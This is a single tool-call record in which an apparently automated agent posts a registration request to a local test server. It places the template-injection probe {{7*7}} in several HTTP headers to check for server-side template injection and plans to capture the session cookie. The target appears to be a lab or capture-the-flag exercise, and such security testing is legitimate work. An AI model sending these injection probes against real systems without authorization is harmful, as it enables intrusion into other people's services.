# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, POST step1 with {{7*7}} in X-Forwarded-For/Referer/User-Agent headers and safe name, capture session cookie from 302 response","directly_call_identifier":"post_step1_header_ssti","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: csrftoken=uIrh5CPVYG3p0uTrTK1QkEBgYDEcgfl9\nX-Forwarded-For: {{7*7}}\nX-Real-IP: {{7*7}}\nReferer: {{7*7}}\nUser-Agent: {{7*7}}\nAccept-Language: {{7*7}}","https":"auto","method":"POST","post-params":"csrfmiddlewaretoken=mrq8MejwdVUZrGwiulwJ5LsFWJCyyO4TGZHfHGYh1rNeh0fzdVnpffTLKc6AETfS\u0026name=headercheck\u0026password=TestPassword123!","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32831/accounts/register/step1/"}}
```

